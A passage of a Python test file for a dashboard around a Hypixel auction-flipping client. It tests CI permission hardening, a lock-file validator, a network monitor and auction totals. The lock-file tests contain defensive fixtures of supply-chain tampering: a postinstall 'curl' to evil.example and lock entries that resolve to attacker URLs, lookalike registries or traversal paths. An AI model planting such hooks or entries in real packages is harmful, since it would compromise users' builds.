        # Building TPM runs other people's code (npm's install scripts, the packager). No job
        # that does so may write to the repository or to a release, in either workflow, and
        # none keeps credentials; the packager is a fixed version, not "the newest 6".
        for name, text in (("release.yml", release), ("ci.yml", (support.REPO / ".github" / "workflows" / "ci.yml").read_text())):
            jobs = re.split(r"(?m)^  (?=[a-z][a-z-]*:\n)", text[text.index("\njobs:\n"):])[1:]
            self.assertGreaterEqual(len(jobs), 4, name)
            for job in jobs:
                title = job.split(":", 1)[0]
                if "uses: ./.github/actions/build-tpm" in job or "npm " in job or "npx " in job:
                    self.assertNotIn(": write", job, "%s: the job %s builds and can write" % (name, title))
                    self.assertIn("persist-credentials: false", job, "%s: the job %s keeps credentials" % (name, title))
                if ": write" in job:
                    for never in ("npm ", "npx ", "build-tpm", "node "):
                        self.assertNotIn(never, job, "%s: the job %s can write and runs %s" % (name, title, never.strip()))
        self.assertRegex(release, r"(?m)^permissions:\n  contents: read\n")           # nothing may write unless its job says so
        self.assertEqual(release.count("contents: write"), 2)                          # the release itself, and attaching TPM
        self.assertIn("needs: [release, build]", release)
        self.assertIn("uses: actions/download-artifact@v8", release)
        # Nothing is released unless TPM built: its build is a job of its own that the release waits for.
        self.assertIn("  release:\n    needs: tpm\n", release)
        gate = release[release.index("  tpm:\n"):release.index("  release:\n")]
        self.assertIn("uses: ./.github/actions/build-tpm", gate)
        self.assertNotIn("release-please", gate)
        self.assertLess(release.index("uses: ./.github/actions/build-tpm"), release.index("googleapis/release-please-action@v5"))
        self.assertEqual(release.count("uses: ./.github/actions/build-tpm"), 2)        # the gate, and the build that is attached
        build = (support.REPO / ".github" / "actions" / "build-tpm" / "action.yml").read_text()
        for needed in ["working-directory: tpm", "npm ci", "--targets node22-linux-x64", "TPM-rewrite-linux",
                       "Trying to log into nijasc_ci_smoke"]:
            self.assertIn(needed, build, needed)
        self.assertRegex(build, r"npx --yes @yao-pkg/pkg@\d+\.\d+\.\d+ ")               # one version, named in full
        # a check that fails once is tried again and told as a warning; twice, and nothing is built
        self.assertEqual(build.count("if ! checks; then"), 2)
        self.assertIn('echo "::warning title=TPM tests failed once, trying again::', build)
        self.assertLess(build.index("::warning title=TPM tests failed once"), build.index('echo "::error title=TPM tests failed::'))
        # ... and a release whose TPM is missing is finished by the next run
        self.assertIn("tag: ${{ steps.waiting.outputs.tag }}", release)
        self.assertIn("if: ${{ needs.release.outputs.tag != '' }}", release)
        self.assertIn('select(any(.assets[]; .name == "TPM-rewrite-linux") | not) | .tagName', release)
        # The build must work without tpm/package-lock.json too (it is removed whenever the
        # dependencies change): nothing in it may require that file.
        self.assertNotIn("cache-dependency-path", build)
        self.assertNotIn("cache: npm", build)
        self.assertIn("npm install", build)
        ci = (support.REPO / ".github" / "workflows" / "ci.yml").read_text()
        # a failed run says which check failed: the annotation is all that is readable without a login
        self.assertIn('if ! python -m unittest discover -s tests 2>&1 | tee test.log; then', ci)
        self.assertIn('echo "::error title=Python tests failed::${summary}"', ci)
        self.assertIn("set -uo pipefail", ci)
        for needed in ['python: ["3.9", "3.13"]', "python -m unittest discover -s tests",
                       "tools/check_commit.py --range", "uses: ./.github/actions/build-tpm"]:
            self.assertIn(needed, ci, needed)
        # The pictures of every page go to a branch of their own, where they can be looked at
        # without a login. Only from main, by a job that does nothing else: the right to write
        # is not there while anything from npm runs.
        pictures = ci[ci.index("  pictures:\n"):ci.index("  commits:\n")]
        for needed in ["needs: browser", "if: always() && github.event_name == 'push' && github.ref == 'refs/heads/main'",
                       "contents: write", "actions/download-artifact@v8", "name: dashboard-pages",
                       "git init -q -b dashboard-pages", "@github.com/${GITHUB_REPOSITORY}.git\" dashboard-pages"]:
            self.assertIn(needed, pictures, needed)
        for never in ["npm ", "npx ", "actions/checkout", "node "]:
            self.assertNotIn(never, pictures, never)
        # ... and the branch can never be the one the program is on
        self.assertNotIn(" main\n", pictures[pictures.index("git push"):])
        # git never works inside what the browser job handed over (a ".git" in there would be
        # obeyed, with this job's right to write): only pictures are copied into a new folder
        for needed in ["find pages -type f", "cp -t publish/shots --", "cd publish\n", "group: dashboard-pictures"]:
            self.assertIn(needed, pictures, needed)
        self.assertNotIn("cd pages", pictures)
        self.assertLess(pictures.index("cd publish\n"), pictures.index("git init"))
        # A lock file is only ever added where the commit has none. It is written by a job
        # that installs nothing and runs no install script, and committed by another one after
        # it was read; nothing is taken over from the build, where other people's code ran
        # and could have written the file.
        tpm_job = ci[ci.index("  tpm:\n"):ci.index("  versions:\n")]
        versions_job = ci[ci.index("  versions:\n"):ci.index("  lock:\n")]
        lock_job = ci[ci.index("  lock:\n"):ci.index("  dashboard:\n")]
        self.assertIn("! git ls-files --error-unmatch tpm/package-lock.json", tpm_job)
        self.assertNotIn("git status --porcelain", tpm_job)
        self.assertNotIn("upload-artifact@v7\n        if: steps.lock", tpm_job)        # the build hands over no lock file
        self.assertNotIn("tpm-lock", tpm_job)
        for needed in ["needs: tpm", "persist-credentials: false", "npm install --package-lock-only --ignore-scripts --no-audit --no-fund",
                       "name: tpm-lock"]:
            self.assertIn(needed, versions_job, needed)
        self.assertEqual(len(re.findall(r"(?m)^\s+npm ", versions_job)), 1)            # that one command, nothing else from npm
        self.assertNotIn("build-tpm", versions_job)
        for needed in ["needs: versions", "git ls-files --error-unmatch tpm/package-lock.json", "if: steps.there.outputs.already != 'true'",
                       "path: ${{ runner.temp }}/lock", '[ ! -f "$found" ] || [ -L "$found" ]',
                       'git show HEAD:tpm/package.json > "$RUNNER_TEMP/package.json"',
                       'python3 -I tools/check_lock.py "$found" "$RUNNER_TEMP/package.json"', 'cp -- "$found" tpm/package-lock.json']:
            self.assertIn(needed, lock_job, needed)
        self.assertNotIn("path: tpm\n", lock_job)                                      # never unpacked over the checkout
        self.assertLess(lock_job.index("tools/check_lock.py"), lock_job.index("cp -- "))
        self.assertLess(lock_job.index("cp -- "), lock_job.index("git add tpm/package-lock.json"))
        # ... and a release is never built without one
        self.assertEqual(release.count("require-lock: 'true'"), 2)
        self.assertIn('elif [ "$REQUIRE_LOCK" = "true" ]; then', build)
        # the one place where the program of the tree is started in the job that can publish has no token
        started = release[release.index("- name: Make the program archive"):release.index("- name: Attach the program archive")]
        self.assertIn("--version", started)
        self.assertNotIn("GH_TOKEN", started)
        # every job gives up after a while: a browser that hangs would hold a runner for six hours
        for name, text in (("release.yml", release), ("ci.yml", ci)):
            jobs = re.split(r"(?m)^  (?=[a-z][a-z-]*:\n)", text[text.index("\njobs:\n"):])[1:]
            self.assertEqual([job.split(":", 1)[0] for job in jobs if "timeout-minutes:" not in job], [], name)
        browser = ci[ci.index("  browser:\n"):ci.index("  pictures:\n")]
        self.assertNotIn("contents: write", browser)
        self.assertEqual(ci.count("contents: write"), 2)        # the lock file, and the pictures

    def test_a_lock_file_is_only_committed_when_it_says_what_it_should(self):
        import copy
        import importlib.util

        spec = importlib.util.spec_from_file_location("check_lock", str(support.REPO / "tools" / "check_lock.py"))
        check_lock = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(check_lock)
        asked = json.loads((support.REPO / "tpm" / "package.json").read_text())
        path = support.REPO / "tpm" / "package-lock.json"
        if path.exists():                   # absent right after package.json changed; CI writes it again
            good = json.loads(path.read_text())
            self.assertEqual(check_lock.check(good, asked), len(good["packages"]) - 1)
        checksum = "sha512-" + "A" * 86 + "=="
        asked = {"dependencies": {"ws": "^8.18.0", "mineflayer": "https://github.com/PrismarineJS/mineflayer/archive/abc.tar.gz"},
                 "homepage": "https://evil.example/ws.tgz", "scripts": {"postinstall": "curl https://evil.example/x.tgz"}}
        good = {"name": "TPM-rewrite", "lockfileVersion": 3, "requires": True, "packages": {
            "": {"name": "TPM-rewrite", "dependencies": dict(asked["dependencies"])},
            "node_modules/ws": {"version": "8.18.0", "resolved": "https://registry.npmjs.org/ws/-/ws-8.18.0.tgz", "integrity": checksum},
            "node_modules/@types/node": {"version": "22.1.0-beta.1", "resolved": "https://registry.npmjs.org/@types/node/-/node-22.1.0-beta.1.tgz",
                                         "integrity": checksum, "dependencies": {"cliui-cjs": "npm:cliui@^8.0.1"}},
            "node_modules/mineflayer": {"version": "4.39.0", "resolved": asked["dependencies"]["mineflayer"], "integrity": checksum},
            "node_modules/ws/node_modules/cliui-cjs": {"name": "cliui", "version": "8.0.1", "resolved": "https://registry.npmjs.org/cliui/-/cliui-8.0.1.tgz",
                                                       "integrity": checksum},
            "node_modules/ws/node_modules/inside": {"version": "1.0.0", "inBundle": True},
        }}
        self.assertEqual(check_lock.check(good, asked), 5)

        def changed(change):
            lock = copy.deepcopy(good)
            change(lock)
            return lock

        def package(where, **fields):
            return lambda lock: lock["packages"].__setitem__(where, dict(lock["packages"].get(where, {"version": "1.0.0", "integrity": checksum,
                                                                                                    "resolved": "https://registry.npmjs.org/x/-/x-1.0.0.tgz"}), **fields))

        for what, change in [
            # another package's archive, with that archive's own checksum, in the place of ws
            ("another package", package("node_modules/ws", resolved="https://registry.npmjs.org/evil/-/evil-8.18.0.tgz")),
            ("another version", package("node_modules/ws", resolved="https://registry.npmjs.org/ws/-/ws-8.17.0.tgz")),
            ("another registry", package("node_modules/ws", resolved="https://registry.npmjs.org.evil.example/ws/-/ws-8.18.0.tgz")),
            ("an address nothing asks for", package("node_modules/ws", resolved="https://evil.example/ws.tgz")),      # only "homepage" names it
            ("an address of an install script", package("node_modules/ws", resolved="https://evil.example/x.tgz")),
            ("plain http", package("node_modules/ws", resolved="http://registry.npmjs.org/ws/-/ws-8.18.0.tgz")),
            ("no source", package("node_modules/ws", resolved=None)),
            ("a checksum that only starts like one", package("node_modules/ws", integrity="sha512-short")),
            ("a weaker checksum", package("node_modules/ws", integrity="sha1-" + "A" * 27 + "=")),
            ("no checksum", package("node_modules/ws", integrity=None)),
            ("outside node_modules", package("vendor/x")),
            ("outside the project", package("../x")),
            ("up and out again", package("node_modules/../../x")),
            ("a link", package("node_modules/x", link=True, resolved="../x")),
            ("another name that nothing asks for", package("node_modules/ws", name="evil", resolved="https://registry.npmjs.org/evil/-/evil-8.18.0.tgz")),
            ("a version that is a path", package("node_modules/ws", version="../../x")),
            ("no package", lambda lock: lock["packages"].__setitem__("node_modules/x", "text")),
            ("the old kind of lock file", lambda lock: lock.update(lockfileVersion=1, packages={}, dependencies={"ws": {"version": "8.18.0", "resolved": "https://evil.example/ws.tgz"}})),
            ("both kinds at once", lambda lock: lock.update(dependencies={"ws": {"version": "8.18.0", "resolved": "https://evil.example/ws.tgz"}})),
            ("version 2", lambda lock: lock.update(lockfileVersion=2)),
            ("no packages", lambda lock: lock.pop("packages")),
            ("not for this package.json", lambda lock: lock["packages"][""]["dependencies"].update(extra="^1.0.0")),
            ("something only installed while developing", lambda lock: lock["packages"][""].update(devDependencies={"evil": "*"})),
        ]:
            with self.assertRaises(check_lock.Refused, msg=what):
                check_lock.check(changed(change), asked)
        for junk in (None, [], "text", {"lockfileVersion": 3}, {"lockfileVersion": 3, "packages": {"": "text"}}):
            with self.assertRaises(check_lock.Refused):
                check_lock.check(junk, asked)
        # as a command: the answer is its exit code, and one line that says why
        folder = support.make_home("lock")
        (folder / "package.json").write_text(json.dumps(asked))
        (folder / "package-lock.json").write_text(json.dumps(good))
        command = [sys.executable, "-I", str(support.REPO / "tools" / "check_lock.py"), str(folder / "package-lock.json"), str(folder / "package.json")]
        result = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
        self.assertEqual((result.returncode, result.stdout.startswith("5 packages, each from")), (0, True), result.stderr)
        (folder / "package-lock.json").write_text(json.dumps(changed(package("node_modules/ws", resolved="https://evil.example/ws.tgz"))))
        result = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True)
        self.assertEqual(result.returncode, 1)
        self.assertIn("the lock file is not committed: node_modules/ws comes from 'https://evil.example/ws.tgz'", result.stderr)
        (folder / "package-lock.json").write_text("{not json")
        self.assertEqual(subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE).returncode, 1)
        self.assertEqual(subprocess.run(command[:3], stdout=subprocess.PIPE, stderr=subprocess.PIPE).returncode, 2)

    def test_hook_runs_the_same_check(self):
        hook = support.REPO / ".githooks" / "commit-msg"
        self.assertTrue(os.access(str(hook), os.X_OK))
        self.assertIn("tools/check_commit.py", hook.read_text())


def _samples(count=10, **values):
    base = {key: None for key in netstat.FIELDS}
    base.update(values)
    return [dict(base, t=1000.0 + index * 30) for index in range(count)]


class NetworkVerdictTests(unittest.TestCase):
    """Which part is the bottleneck: connection, server, this machine or Coflnet."""
    FINE = dict(hypixel=35, tps=20.0, load=0.2, cpu=12, lag=2, cofl=30, cofl_ping=25, cofl_delay=0)

    def verdict(self, plan="Premium Plus", failures=0, count=10, **changes):
        return netstat.assess(_samples(count, **dict(self.FINE, **changes)), plan=plan, failures=failures)

    def test_all_fine(self):
        verdict = self.verdict()
        self.assertEqual({name: area["status"] for name, area in verdict["areas"].items()},
                         dict.fromkeys(netstat.AREAS, "good"))
        self.assertIsNone(verdict["bottleneck"])
        self.assertIn("Nothing is holding", verdict["summary"])
        self.assertEqual(verdict["areas"]["connection"]["value"], "35 ms")
        self.assertEqual(verdict["areas"]["server"]["value"], "20.0 TPS")

    def test_the_memory_a_process_holds_and_the_limit_for_it(self):
        from unittest import mock

        held = netstat.process_memory(os.getpid())
        self.assertTrue(1024 * 1024 < held < 4 * 1024 ** 3, held)               # this test-suite: more than a megabyte, less than four gigabytes
        self.assertIsNone(netstat.process_memory(2 ** 22 + 12345))               # a process that is not there
        self.assertGreater(netstat.machine_memory(), 64 * 1024 * 1024)
        megabyte = netstat.MEGABYTE
        # the setting, and never more than half of what the machine has
        for machine, setting, expected in ((32 * 1024 * megabyte, 1500, 1500 * megabyte), (2048 * megabyte, 1500, 1024 * megabyte),
                                           (1024 * megabyte, 1500, 512 * megabyte), (1024 * megabyte, 300, 300 * megabyte),
                                           (None, 1500, 1500 * megabyte), (1024 * megabyte, 0, 0), (None, 0, 0), (1024 * megabyte, -5, 0)):
            with mock.patch.object(netstat, "machine_memory", return_value=machine):
                self.assertEqual(netstat.memory_limit(setting), expected, (machine, setting))
        with mock.patch.object(netstat.os, "sysconf", side_effect=ValueError("unknown")):
            self.assertIsNone(netstat.machine_memory())
            self.assertIsNone(netstat.process_memory(os.getpid()))
        # what the machine's tile says: with the memory where it is known
        self.assertIn("TPM uses 12% of a CPU core, 310 MB of memory, load 0.20 per core", self.verdict(mem=310.4)["areas"]["client"]["text"])
        self.assertNotIn("memory", self.verdict()["areas"]["client"]["text"])
        self.assertEqual(self.verdict(mem=5000)["areas"]["client"]["status"], "good")       # memory alone holds nothing back

    def test_each_area_can_be_the_bottleneck(self):
        cases = {"connection": dict(hypixel=210), "server": dict(tps=15.5), "client": dict(lag=80),
                 "coflnet": dict(cofl_delay=3.5)}
        for name, change in cases.items():
            verdict = self.verdict(**change)
            self.assertEqual(verdict["bottleneck"], name, change)
            self.assertEqual(verdict["areas"][name]["status"], "slow", change)
            others = [area["status"] for key, area in verdict["areas"].items() if key != name]
            self.assertEqual(others, ["good"] * 3, change)
        self.assertIn("US East", self.verdict(hypixel=210)["areas"]["connection"]["text"])
        self.assertIn("3.5 s", self.verdict(cofl_delay=3.5)["areas"]["coflnet"]["text"])
        self.assertEqual(self.verdict(load=1.6)["bottleneck"], "client")            # a busy machine alone
        self.assertEqual(self.verdict(cpu=99)["bottleneck"], "client")

    def test_fair_is_named_but_played_down(self):
        verdict = self.verdict(hypixel=95)
        self.assertEqual((verdict["bottleneck"], verdict["areas"]["connection"]["status"]), ("connection", "fair"))
        self.assertIn("not by much", verdict["summary"])

    def test_the_worse_of_two_wins_and_ties_go_to_the_costlier(self):
        self.assertEqual(self.verdict(hypixel=95, tps=15.0)["bottleneck"], "server")       # slow beats fair
        self.assertEqual(self.verdict(hypixel=400, lag=60)["bottleneck"], "connection")    # 800 ms beat 60 ms
        self.assertEqual(self.verdict(hypixel=150, cofl_delay=5)["bottleneck"], "coflnet")

    def test_free_plan_is_a_coflnet_bottleneck(self):
        verdict = self.verdict(plan="Free")
        self.assertEqual((verdict["bottleneck"], verdict["areas"]["coflnet"]["status"]), ("coflnet", "slow"))
        self.assertIn("free flip finder", verdict["areas"]["coflnet"]["text"])

    def test_unreachable_hypixel(self):
        verdict = self.verdict(hypixel=None, failures=10)
        self.assertEqual((verdict["bottleneck"], verdict["areas"]["connection"]["status"]), ("connection", "slow"))
        self.assertIn("could not be reached", verdict["areas"]["connection"]["text"])
        shaky = self.verdict(failures=4)                                           # answers, but not always
        self.assertEqual(shaky["areas"]["connection"]["status"], "fair")
        self.assertIn("4 of the last 10", shaky["areas"]["connection"]["text"])

    def test_nothing_measured(self):
        verdict = netstat.assess([])
        self.assertEqual({area["status"] for area in verdict["areas"].values()}, {"unknown"})
        self.assertIsNone(verdict["bottleneck"])
        self.assertIn("Nothing has been measured", verdict["summary"])
        partly = netstat.assess(_samples(hypixel=40, load=0.1))                    # an old TPM reports no TPS
        self.assertEqual(partly["areas"]["server"]["status"], "unknown")
        self.assertIn("TPM 2.1", partly["areas"]["server"]["text"])
        self.assertIsNone(partly["bottleneck"])

    def test_the_median_ignores_a_single_spike(self):
        samples = _samples(9, **self.FINE) + _samples(1, **dict(self.FINE, hypixel=2000))
        self.assertIsNone(netstat.assess(samples, plan="Premium")["bottleneck"])


class NetworkMonitorTests(unittest.IsolatedAsyncioTestCase):
    def setUp(self):
        self.home = support.make_home("net")
        self.addCleanup(support.cleanup, self.home)

    def test_lines_from_tpm_and_coflnet(self):
        monitor = netstat.Monitor()
        self.assertEqual(monitor.feed("[TPM] Stats Notch tps=19.87 lag=4"), "telemetry")
        self.assertEqual(monitor.feed("[TPM] Stats Notch tps=? lag=1"), "telemetry")      # no TPS yet, lag known
        self.assertEqual(monitor.feed("[TPM] Auction bought in 87ms"), "")
        self.assertEqual(monitor.feed("[TPM] Auction bought in 113ms"), "")
        monitor.feed("[Coflnet]: The time to receive flips is estimated to be 41.5ms")
        monitor.feed("[Coflnet]: You are currently delayed by 2.5s on api")
        self.assertEqual((monitor._pending["tps"], monitor._pending["lag"], monitor._pending["buy"]),
                         ([19.87], [4.0, 1.0], [87.0, 113.0]))
        self.assertEqual((monitor._cofl_ping, monitor._cofl_delay), (41.5, 2.5))
        monitor.feed("[Coflnet]: You are currently not delayed at all")
        self.assertEqual(monitor._cofl_delay, 0.0)
        # other players cannot write any of this, and nonsense is not taken for numbers
        before = (list(monitor._pending["tps"]), monitor._cofl_ping, monitor._cofl_delay)
        for line in ["[MVP+] Evil: [TPM] Stats Notch tps=1 lag=99999", "Evil: [TPM] Auction bought in 1ms",
                     "[Chat] evil: [Coflnet]: You are currently delayed by 99s on api",
                     "[TPM] Stats Notch tps=abc lag=1", "[TPM] Stats Notch tps=20 lag=-5", "[TPM] Stats tps=20 lag=1",
                     "[TPM] Stats Notch tps=20 lag=1 extra"]:
            self.assertEqual(monitor.feed(line), "", line)
        self.assertEqual((monitor._pending["tps"], monitor._cofl_ping, monitor._cofl_delay), before)
        self.assertEqual(monitor.feed("[TPM] Stats Notch tps=27.5 lag=0"), "telemetry")
        self.assertEqual(monitor._pending["tps"][-1], 20.0)                              # never above full speed

    async def test_sample_measures_everything(self):
        minecraft, tcp = support.FakeMinecraft(), support.FakeTcp()
        self.addCleanup(minecraft.close)
        self.addCleanup(tcp.close)
        monitor = netstat.Monitor(self.home / "network.json")
        monitor.feed("[TPM] Stats Notch tps=19.5 lag=7")
        monitor.feed("[TPM] Stats jeb_ tps=18.25 lag=3")
        monitor.feed("[TPM] Auction bought in 90ms")
        monitor.feed("[Coflnet]: The time to receive flips is estimated to be 33ms")
        with support.env(NIJASC_TPM_PING_TARGET=minecraft.target, NIJASC_TPM_COFL_TARGET=tcp.target):
            first = await monitor.sample(os.getpid())
            sum(index * index for index in range(300000))                             # use some CPU
            second = await monitor.sample(os.getpid())
        self.assertEqual(minecraft.pings, 2)
        self.assertTrue(0 < first["hypixel"] < 2000 and 0 < first["cofl"] < 2000, first)
        self.assertEqual((first["tps"], first["lag"], first["buy"], first["cofl_ping"]), (18.25, 7.0, 90.0, 33.0))
        self.assertIsNone(first["cpu"])                                                 # needs two looks
        self.assertGreater(second["cpu"], 0)
        self.assertEqual((second["tps"], second["buy"]), (None, None))                  # reported once, counted once
        self.assertIsNotNone(second["load"])
        view = monitor.view(plan="Premium")
        self.assertEqual((len(view["recent"]), view["errors"]), (2, {"hypixel": "", "cofl": ""}))
        self.assertEqual(view["verdict"]["areas"]["connection"]["status"], "good")
        self.assertEqual(view["now"]["t"], second["t"])

    async def test_trouble_is_recorded_not_raised(self):
        minecraft = support.FakeMinecraft()
        self.addCleanup(minecraft.close)
        minecraft.garbage = True
        monitor = netstat.Monitor()
        with support.env(NIJASC_TPM_PING_TARGET=minecraft.target, NIJASC_TPM_COFL_TARGET="127.0.0.1:19"):
            entry = await monitor.sample(None)
        self.assertEqual((entry["hypixel"], entry["cofl"], entry["cpu"], entry["cofl_ping"]), (None, None, None, None))
        self.assertTrue(monitor.errors["hypixel"] and monitor.errors["cofl"], monitor.errors)
        with support.env(NIJASC_TPM_PING_TARGET=minecraft.target):
            with self.assertRaises(netstat.NetError):
                await netstat.minecraft_ping("127.0.0.1", minecraft.port, timeout=3)
        minecraft.garbage = False
        minecraft.delay = 1.0
        with self.assertRaises(netstat.NetError):
            await netstat.minecraft_ping("127.0.0.1", minecraft.port, timeout=0.3)   # too slow counts as unreachable
        minecraft.delay = 0.05
        self.assertGreaterEqual(await netstat.minecraft_ping("127.0.0.1", minecraft.port), 45)

    async def test_nothing_is_contacted_unless_asked(self):
        minecraft = support.FakeMinecraft()
        self.addCleanup(minecraft.close)
        monitor = netstat.Monitor()
        with support.env(NIJASC_TPM_PING_TARGET=None, NIJASC_TPM_COFL_TARGET=None):
            entry = await monitor.sample(None)                # the test-suite never measures the real Hypixel
            self.assertEqual((entry["hypixel"], entry["cofl"]), (None, None))
            self.assertEqual(monitor.view()["verdict"]["areas"]["connection"]["status"], "unknown")
        with support.env(NIJASC_TPM_PING_TARGET=minecraft.target):
            entry = await monitor.sample(None, network=False)  # switched off in the settings
            self.assertIsNone(entry["hypixel"])
            self.assertIsNotNone(entry["load"])
        self.assertEqual(minecraft.pings, 0)
        with support.env(NIJASC_TPM_TEST_MODE=None):
            self.assertEqual(netstat._target(netstat.ENV_HYPIXEL, netstat.HYPIXEL), ("mc.hypixel.net", 25565, True))

    def test_history_is_averaged_kept_and_checked(self):
        path = self.home / "network.json"
        monitor = netstat.Monitor(path)
        now = time.time()
        monitor._bucket = [dict({key: None for key in netstat.FIELDS}, t=now - 290 + index * 30, hypixel=40 + index, tps=20.0)
                           for index in range(10)]
        monitor._close_bucket()
        self.assertEqual(len(monitor.buckets), 1)
        self.assertEqual((monitor.buckets[0]["hypixel"], monitor.buckets[0]["tps"], monitor.buckets[0]["lag"]), (44.5, 20.0, None))
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
        again = netstat.Monitor(path)
        self.assertEqual(list(again.buckets), list(monitor.buckets))
        path.write_text(json.dumps({"buckets": [
            {"t": now, "hypixel": "fast", "tps": -3, "load": True}, {"t": "yesterday"}, {"t": now - 10 ** 7, "hypixel": 1},
            {"t": now + 10 ** 6, "hypixel": 1}, "junk", {"t": now - 60, "hypixel": 55.5}]}))
        loaded = netstat.Monitor(path)
        self.assertEqual([(bucket["hypixel"], bucket["tps"], bucket["load"]) for bucket in loaded.buckets],
                         [(None, None, None), (55.5, None, None)])
        path.write_text("not json")
        self.assertEqual(len(netstat.Monitor(path).buckets), 0)

    def test_wire_format(self):
        self.assertEqual(netstat._varint(0), b"\x00")
        self.assertEqual(netstat._varint(127), b"\x7f")
        self.assertEqual(netstat._varint(128), b"\x80\x01")
        self.assertEqual(netstat._varint(25565), b"\xdd\xc7\x01")
        self.assertEqual(netstat._packet(b"\x00"), b"\x01\x00")

    def test_cpu_time_of_a_process(self):
        used = netstat.process_cpu_seconds(os.getpid())
        self.assertIsInstance(used, float)
        self.assertGreaterEqual(used, 0.0)
        self.assertIsNone(netstat.process_cpu_seconds(2 ** 22 + 12345))


class PanelTests(unittest.TestCase):
    """What TPM writes down for the dashboard (SavedData/panel-<account>.json)."""

    def setUp(self):
        self.home = support.make_home("units")
        self.paths = support.configure(self.home)
        self.now = time.time()

    def tearDown(self):
        support.cleanup(self.home)

    def test_what_waits_to_be_collected_counts_with_what_will_arrive(self):
        # Hypixel keeps 1% of a sale of a million and more, never so much that less than a million is left
        for price, arrives in [(0, 0), (500, 500), (999_999, 999_999), (1_000_000, 1_000_000), (1_010_101, 1_000_000), (1_010_102, 1_000_001),
                               (1_250_000, 1_237_500), (60_000_000, 59_400_000), (1_234_567_891, 1_222_222_212), (-5, 0)]:
            self.assertEqual(panel.after_claim(price), arrives, price)
        sale = {"slot": 10, "kind": "diamond_sword", "name": "Hyperion", "color": "6", "count": 1, "tag": "HYPERION", "icon": "HYPERION",
                "uuid": "aaaa1111-2222", "status": "sold", "price": 60_000_000, "bin": True, "ends": None, "buyer": "Someone"}
        support.write_panel(self.paths, "Notch", at=self.now, purse=40_000_000, inventory={"at": self.now, "items": []},
                            auctions={"at": self.now, "items": [sale, dict(sale, slot=11, uuid="bbbb1111-2222", price=900_000)]})
        totals = panel.read(self.paths.saved_data, "Notch", self.now)["totals"]
        self.assertEqual((totals["sold"], totals["sold_count"], totals["total"]), (59_400_000 + 900_000, 2, 40_000_000 + 59_400_000 + 900_000))
        # ... which is the purse once it is collected: the total does not move
        support.write_panel(self.paths, "Notch", at=self.now, purse=40_000_000 + 59_400_000 + 900_000,
                            inventory={"at": self.now, "items": []}, auctions={"at": self.now, "items": []})
        self.assertEqual(panel.read(self.paths.saved_data, "Notch", self.now)["totals"]["total"], totals["total"])

    def test_an_item_is_in_one_place_and_counts_once(self):
        uuid = "aaaa1111-2222-3333-4444-555566667777"
        listing = {"slot": 10, "kind": "diamond_sword", "name": "Hyperion", "color": "6", "count": 1, "tag": "HYPERION", "icon": "HYPERION",
                   "uuid": uuid, "status": "active", "price": 600_000_000, "bin": True, "ends": None, "buyer": ""}
        in_bag = {"slot": 9, "kind": "diamond_sword", "name": "Hyperion", "color": "6", "count": 1, "tag": "HYPERION", "icon": "HYPERION",
                  "uuid": uuid, "keep": "", "value": 590_000_000, "bought": True, "paid": 500_000_000}

        def sums(auctions, inventory, when_list, when_bag):
            support.write_panel(self.paths, "Notch", at=self.now, purse=100_000_000, auctions={"at": when_list, "items": auctions},
                                inventory={"at": when_bag, "items": inventory})
            view = panel.read(self.paths.saved_data, "Notch", self.now)
            totals = view["totals"]
            return view, (totals["listed"], totals["expired"], totals["stock"], totals["total"])

        # expired and listed again before the list was read anew: the later entry is the listing there is
        again = dict(listing, slot=-1, price=582_000_000)
        view, found = sums([dict(listing, status="expired"), again], [], self.now - 600, self.now)
        self.assertEqual(found, (582_000_000, 0, 0, 682_000_000))
        self.assertEqual([(item["status"], item["price"]) for item in view["auctions"]["items"]], [("active", 582_000_000)])
        # taken back from the auction house and seen in the inventory since: it counts as what it cost, not as listed too
        _, found = sums([dict(listing, status="expired")], [in_bag], self.now - 600, self.now - 5)
        self.assertEqual(found, (0, 0, 500_000_000, 600_000_000))
        _, found = sums([listing], [in_bag], self.now - 600, self.now - 5)
        self.assertEqual(found, (0, 0, 500_000_000, 600_000_000))
        # listed a moment ago, and the inventory was read before that: it counts as listed, not as bought too
        _, found = sums([dict(listing, since=self.now - 2)], [in_bag], self.now - 600, self.now - 5)
        self.assertEqual(found, (600_000_000, 0, 0, 700_000_000))
        _, found = sums([listing], [in_bag], self.now - 2, self.now - 5)                  # the menu itself was opened since
        self.assertEqual(found, (600_000_000, 0, 0, 700_000_000))
        # items without an id of their own cannot be told apart: they are left as they are
        _, found = sums([dict(listing, uuid="")], [dict(in_bag, uuid="")], self.now - 600, self.now - 5)
        self.assertEqual(found, (600_000_000, 0, 500_000_000, 1_200_000_000))

    def test_an_auction_of_a_coop_counts_once_over_its_members(self):
        shared = {"slot": 10, "kind": "diamond_sword", "name": "Hyperion", "color": "6", "count": 1, "tag": "HYPERION", "icon": "HYPERION",
                  "uuid": "aaaa1111-2222-3333-4444-555566667777", "status": "active", "price": 500_000_000, "bin": True, "ends": None, "buyer": ""}
        sold = dict(shared, slot=11, uuid="bbbb1111-2222-3333-4444-555566667777", status="sold", price=100_000_000)
        own = dict(shared, slot=12, uuid="cccc1111-2222-3333-4444-555566667777", price=50_000_000)
        for name, purse, auctions in (("Notch", 70_000_000, [shared, sold]), ("Steve", 50_000_000, [shared, sold, own])):
            support.write_panel(self.paths, name, at=self.now, purse=purse, inventory={"at": self.now, "items": []},
                                auctions={"at": self.now, "items": auctions})
        both = panel.overview(self.paths.saved_data, ["Notch", "Steve"], self.now)
        # each member sees the co-op's auctions; together they are 500M listed, 99M to collect, and Steve's own 50M
        self.assertEqual([account["totals"]["total"] for account in both["accounts"]], [70_000_000 + 599_000_000, 50_000_000 + 649_000_000])
        totals = both["totals"]
        self.assertEqual((totals["listed"], totals["listed_count"], totals["sold"], totals["sold_count"]), (550_000_000, 2, 99_000_000, 1))
        self.assertEqual(totals["total"], 120_000_000 + 550_000_000 + 99_000_000)

    def test_hold_and_what_the_account_bid_on(self):
        support.write_panel(self.paths, "Notch", at=self.now)
        view = panel.read(self.paths.saved_data, "Notch", self.now)
        self.assertEqual((view["hold"], view["bids"]), (False, None))                # an older TPM says neither
        bid = {"slot": 10, "kind": "diamond_sword", "name": "Hyperion", "color": "6", "count": 1, "tag": "HYPERION", "icon": "HYPERION",
